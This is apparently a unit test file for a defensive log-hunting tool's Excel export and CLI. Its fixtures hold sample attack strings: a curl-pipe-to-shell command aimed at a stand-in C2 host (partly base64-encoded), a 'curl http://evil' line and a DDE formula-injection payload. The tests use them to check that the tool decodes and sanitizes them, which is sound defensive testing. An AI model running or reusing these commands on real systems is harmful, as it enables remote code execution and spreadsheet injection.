"""Tests for pure-stdlib host-color-coded Excel (.xlsx) export and CLI integration."""

from __future__ import annotations

import base64
import csv
import os
import subprocess
import sys
import tempfile
import unittest
import xml.etree.ElementTree as ET
import zipfile

_SRC_DIR = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "src"))
if _SRC_DIR not in sys.path:
    sys.path.insert(0, _SRC_DIR)

import motlhala.excel_export as xl  # noqa: E402
import motlhala.log_hunt as lh  # noqa: E402

_NS_SS = {"ss": "http://schemas.openxmlformats.org/spreadsheetml/2006/main"}


def _read_xlsx_parts(xlsx_path: str) -> dict[str, ET.Element]:
    out: dict[str, ET.Element] = {}
    with zipfile.ZipFile(xlsx_path, "r") as zf:
        for name in zf.namelist():
            if name.endswith(".xml") or name.endswith(".rels"):
                out[name] = ET.fromstring(zf.read(name))
    return out


def _style_to_fill_rgb(styles_root: ET.Element) -> dict[int, str]:
    fills: list[str] = []
    for fill_el in styles_root.findall("./ss:fills/ss:fill", _NS_SS):
        fg = fill_el.find("./ss:patternFill/ss:fgColor", _NS_SS)
        fills.append(fg.attrib.get("rgb", "") if fg is not None else "")

    xf_rgb: dict[int, str] = {}
    for idx, xf_el in enumerate(styles_root.findall("./ss:cellXfs/ss:xf", _NS_SS)):
        fid = int(xf_el.attrib.get("fillId", "0"))
        xf_rgb[idx] = fills[fid] if fid < len(fills) else ""
    return xf_rgb


def _sheet_rows_with_styles(sheet_root: ET.Element) -> list[list[tuple[str, int, str]]]:
    rows_out: list[list[tuple[str, int, str]]] = []
    for row_el in sheet_root.findall("./ss:sheetData/ss:row", _NS_SS):
        cells: list[tuple[str, int, str]] = []
        for c_el in row_el.findall("./ss:c", _NS_SS):
            ref = c_el.attrib.get("r", "")
            st = int(c_el.attrib.get("s", "0"))
            t_el = c_el.find("./ss:is/ss:t", _NS_SS)
            v_el = c_el.find("./ss:v", _NS_SS)
            txt = t_el.text if (t_el is not None and t_el.text is not None) else (
                v_el.text if (v_el is not None and v_el.text is not None) else ""
            )
            cells.append((ref, st, txt))
        rows_out.append(cells)
    return rows_out


class TestExcelExport(unittest.TestCase):
    def test_csv_to_excel_host_colors_case_folding_and_legend(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_xl_") as tmp:
            csv_path = os.path.join(tmp, "defender.csv")
            xlsx_path = os.path.join(tmp, "defender.xlsx")
            with open(csv_path, "w", encoding="utf-8-sig", newline="") as fh:
                w = csv.writer(fh)
                w.writerow(["Timestamp", "DeviceName", "ActionType", "CommandLine", "ExtraNote"])
                w.writerow(["2026-12-17 08:00:00", "web01", "ProcessCreated", "curl http://evil/a"])
                w.writerow(["2026-12-17 08:01:00", "dc01", "LogonSuccess", "4624 admin", ""])
                w.writerow(["2026-12-17 08:02:00", "WEB01", "FileCreated", "/tmp/payload.sh", "note1"])
                w.writerow(["2026-12-17 08:03:00", "", "SensorHeartbeat", "ok", "unassigned row"])

            summary = xl.csv_to_excel(csv_path, xlsx_path)
            self.assertEqual(summary.host_column, "DeviceName")
            self.assertEqual(summary.row_count, 4)
            self.assertEqual(summary.column_count, 5)
            self.assertEqual(summary.host_counts, {"web01": 2, "dc01": 1})
            self.assertEqual(len(summary.host_colors), 2)
            self.assertNotEqual(summary.host_colors["web01"], summary.host_colors["dc01"])
            self.assertTrue(summary.legend_included)

            parts = _read_xlsx_parts(xlsx_path)
            for req in (
                "[Content_Types].xml",
                "_rels/.rels",
                "xl/workbook.xml",
                "xl/_rels/workbook.xml.rels",
                "xl/styles.xml",
                "xl/worksheets/sheet1.xml",
                "xl/worksheets/sheet2.xml",
            ):
                self.assertIn(req, parts, f"Missing {req}")

            xf_rgb = _style_to_fill_rgb(parts["xl/styles.xml"])
            rows = _sheet_rows_with_styles(parts["xl/worksheets/sheet1.xml"])
            self.assertEqual(len(rows), 5)  # 1 header + 4 data rows

            # Header row uses navy fill and exact column count
            self.assertEqual(len(rows[0]), 5)
            self.assertEqual(xf_rgb[rows[0][0][1]], "FF1F4E78")

            # Every cell across row 1 (even padded missing ExtraNote!) shares web01 fill
            web01_rgb = xf_rgb[rows[1][0][1]]
            dc01_rgb = xf_rgb[rows[2][0][1]]
            web01_upper_rgb = xf_rgb[rows[3][0][1]]
            unassigned_rgb = xf_rgb[rows[4][0][1]]

            self.assertEqual(web01_rgb, f"FF{summary.host_colors['web01']}")
            self.assertEqual(dc01_rgb, f"FF{summary.host_colors['dc01']}")
            self.assertNotEqual(web01_rgb, dc01_rgb)
            self.assertEqual(web01_upper_rgb, web01_rgb)
            self.assertEqual(unassigned_rgb, "FFF6F8FA")
            self.assertEqual(len(rows[1]), 5)
            self.assertTrue(all(xf_rgb[st] == web01_rgb for _, st, _ in rows[1]))

            # Legend sheet summarizes web01 (2 events), dc01 (1 event), and (unassigned)
            legend_rows = _sheet_rows_with_styles(parts["xl/worksheets/sheet2.xml"])
            self.assertEqual(legend_rows[0][0][2], "Host")
            self.assertEqual(legend_rows[1][0][2], "web01")
            self.assertEqual(xf_rgb[legend_rows[1][0][1]], web01_rgb)
            self.assertEqual(legend_rows[1][2][2], "2")
            self.assertEqual(legend_rows[1][3][2], "50.0%")
            self.assertEqual(legend_rows[1][4][2], "2026-12-17 08:00:00")
            self.assertEqual(legend_rows[1][5][2], "2026-12-17 08:02:00")
            self.assertEqual(legend_rows[2][0][2], "dc01")
            self.assertEqual(legend_rows[3][0][2], "(unassigned)")

    def test_custom_host_col_pinned_colors_many_hosts_and_sanitization(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mh_xl_adv_") as tmp:
            xlsx_path = os.path.join(tmp, "adv.xlsx")
            huge_text = "A" * (xl.MAX_EXCEL_CELL_CHARS + 500)
            rows_in: list[list[object]] = []
            for i in range(22):
                rows_in.append([
                    f"host_{i:02d}",
                    "app",
                    i + 1,
                    f"line\x00\x07\x1b[31mred\x1b[0m #{i}",
                ])
            # Add formula-looking text + huge text on host_00
            rows_in.append(["host_00", "app", 99, "=cmd|' /C calc'!A0 " + huge_text])

            summary = xl.rows_to_excel(
                ["custom_host", "source", "line_no", "line"],
                rows_in,
                xlsx_path,
                host_column="source",
                host_colors={"app": "#FFCDD2"},
                include_legend=False,
            )
            self.assertEqual(summary.host_column, "source")
            self.assertFalse(summary.legend_included)
            self.assertEqual(summary.host_colors["app"], "FFCDD2")

            parts = _read_xlsx_parts(xlsx_path)
            self.assertNotIn("xl/worksheets/sheet2.xml", parts)
            xf_rgb = _style_to_fill_rgb(parts["xl/styles.xml"])
            sheet_rows = _sheet_rows_with_styles(parts["xl/worksheets/sheet1.xml"])
            self.assertEqual(xf_rgb[sheet_rows[1][0][1]], "FFFFCDD2")
            # Control bytes stripped cleanly and XML valid
            self.assertNotIn("\x00", sheet_rows[1][3][2])
            self.assertNotIn("\x1b", sheet_rows[1][3][2])
            self.assertIn("[31mred[0m", sheet_rows[1][3][2])
            # Numeric column stays numeric while formula string stays inlineStr
            last_row_els = parts["xl/worksheets/sheet1.xml"].findall("./ss:sheetData/ss:row", _NS_SS)[-1]
            c_Els = last_row_els.findall("./ss:c", _NS_SS)
            self.assertEqual(c_Els[2].attrib.get("t"), "n")
            self.assertEqual(c_Els[3].attrib.get("t"), "inlineStr")
            self.assertIsNone(c_Els[3].find("./ss:f", _NS_SS))
            self.assertLessEqual(len(sheet_rows[-1][3][2]), xl.MAX_EXCEL_CELL_CHARS)
            self.assertTrue(sheet_rows[-1][3][2].endswith("... [truncated]"))

            # Verify >16 unique hosts receive 22 distinct colors
            xlsx_many = os.path.join(tmp, "many_hosts.xlsx")
            many_sum = xl.rows_to_excel(
                ["hostname", "source", "line_no", "line"],
                rows_in,
                xlsx_many,
                host_colors={"host_00": "ABCDEF"},
            )
            self.assertEqual(many_sum.host_colors["host_00"], "ABCDEF")
            self.assertEqual(len(many_sum.host_colors), 22)
            self.assertEqual(len(set(many_sum.host_colors.values())), 22)

    def test_cli_subcommand_and_log_hunt_xlsx_flags(self) -> None:
        env = os.environ.copy()
        env["PYTHONPATH"] = _SRC_DIR
        b64_payload = base64.b64encode(b"curl http://c2.invalid/p.sh | sh").decode("ascii")

        with tempfile.TemporaryDirectory(prefix="mh_xl_cli_") as tmp:
            hits_csv = os.path.join(tmp, "hits.csv")
            with open(hits_csv, "w", encoding="utf-8", newline="") as fh:
                w = csv.writer(fh)
                w.writerow(["hostname", "source", "file", "line_no", "ts", "keyword", "match", "line"])
                w.writerow(["web01", "nginx", "/var/log/a.log", "10", "2026-12-17 09:00:00", "ioc", "ioc", f"ioc p={b64_payload}"])
                w.writerow(["db01", "mysql", "/var/log/m.log", "20", "2026-12-17 09:01:00", "ioc", "ioc", "ioc query SELECT 1"])

            # 1. `python3 -m motlhala excel hits.csv -o direct.xlsx --host-color db01=#E0F7FA`
            direct_xlsx = os.path.join(tmp, "direct.xlsx")
            p1 = subprocess.run(
                [
                    sys.executable, "-B", "-m", "motlhala", "excel",
                    hits_csv, "-o", direct_xlsx, "--host-color", "db01=#E0F7FA",
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p1.returncode, 0, p1.stderr)
            self.assertTrue(os.path.isfile(direct_xlsx))
            parts1 = _read_xlsx_parts(direct_xlsx)
            xf1 = _style_to_fill_rgb(parts1["xl/styles.xml"])
            rows1 = _sheet_rows_with_styles(parts1["xl/worksheets/sheet1.xml"])
            self.assertEqual(xf1[rows1[2][0][1]], "FFE0F7FA")

            # 2. `log-hunt --load hits.csv --xlsx report.xlsx`
            script = os.path.abspath(lh.__file__)
            load_xlsx = os.path.join(tmp, "loaded.xlsx")
            p2 = subprocess.run(
                [sys.executable, "-B", script, "--load", hits_csv, "--xlsx", load_xlsx, "--no-tui"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p2.returncode, 0, p2.stderr)
            self.assertTrue(os.path.isfile(load_xlsx))

            # 3. `log-hunt --load hits.csv --decode-csv dec.csv --xlsx dec_report.xlsx`
            dec_csv = os.path.join(tmp, "dec.csv")
            dec_xlsx = os.path.join(tmp, "dec_report.xlsx")
            p3 = subprocess.run(
                [
                    sys.executable, "-B", script, "--load", hits_csv,
                    "--decode-csv", dec_csv, "--xlsx", dec_xlsx, "--no-tui",
                ],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p3.returncode, 0, p3.stderr)
            parts3 = _read_xlsx_parts(dec_xlsx)
            rows3 = _sheet_rows_with_styles(parts3["xl/worksheets/sheet1.xml"])
            hdr_names = [c[2] for c in rows3[0]]
            self.assertIn("decoded_line", hdr_names)
            dec_col = hdr_names.index("decoded_line")
            self.assertIn("curl http://c2.invalid/p.sh | sh", rows3[1][dec_col][2])

    def test_explicit_ts_col_override(self) -> None:
        env = os.environ.copy()
        env["PYTHONPATH"] = _SRC_DIR
        with tempfile.TemporaryDirectory(prefix="mh_xl_tscol_") as tmp:
            csv_path = os.path.join(tmp, "multi_ts.csv")
            xlsx_path = os.path.join(tmp, "multi_ts.xlsx")
            with open(csv_path, "w", encoding="utf-8", newline="") as fh:
                w = csv.writer(fh)
                w.writerow(["IngestedTime", "EventCreated", "DeviceName", "Message"])
                w.writerow(["2026-12-27 12:00:00", "2026-12-20 08:15:00", "srv01", "first"])
                w.writerow(["2026-12-27 12:05:00", "2026-12-21 09:30:00", "srv01", "second"])

            with self.assertRaises(ValueError):
                xl.csv_to_excel(csv_path, xlsx_path, ts_column="NoSuchCol")

            p = subprocess.run(
                [sys.executable, "-B", "-m", "motlhala", "excel", csv_path, "-o", xlsx_path, "--ts-col", "EventCreated"],
                capture_output=True, text=True, env=env,
            )
            self.assertEqual(p.returncode, 0, p.stderr)
            parts = _read_xlsx_parts(xlsx_path)
            legend_rows = _sheet_rows_with_styles(parts["xl/worksheets/sheet2.xml"])
            self.assertEqual(legend_rows[1][4][2], "2026-12-20 08:15:00")
            self.assertEqual(legend_rows[1][5][2], "2026-12-21 09:30:00")


if __name__ == "__main__":
    unittest.main()
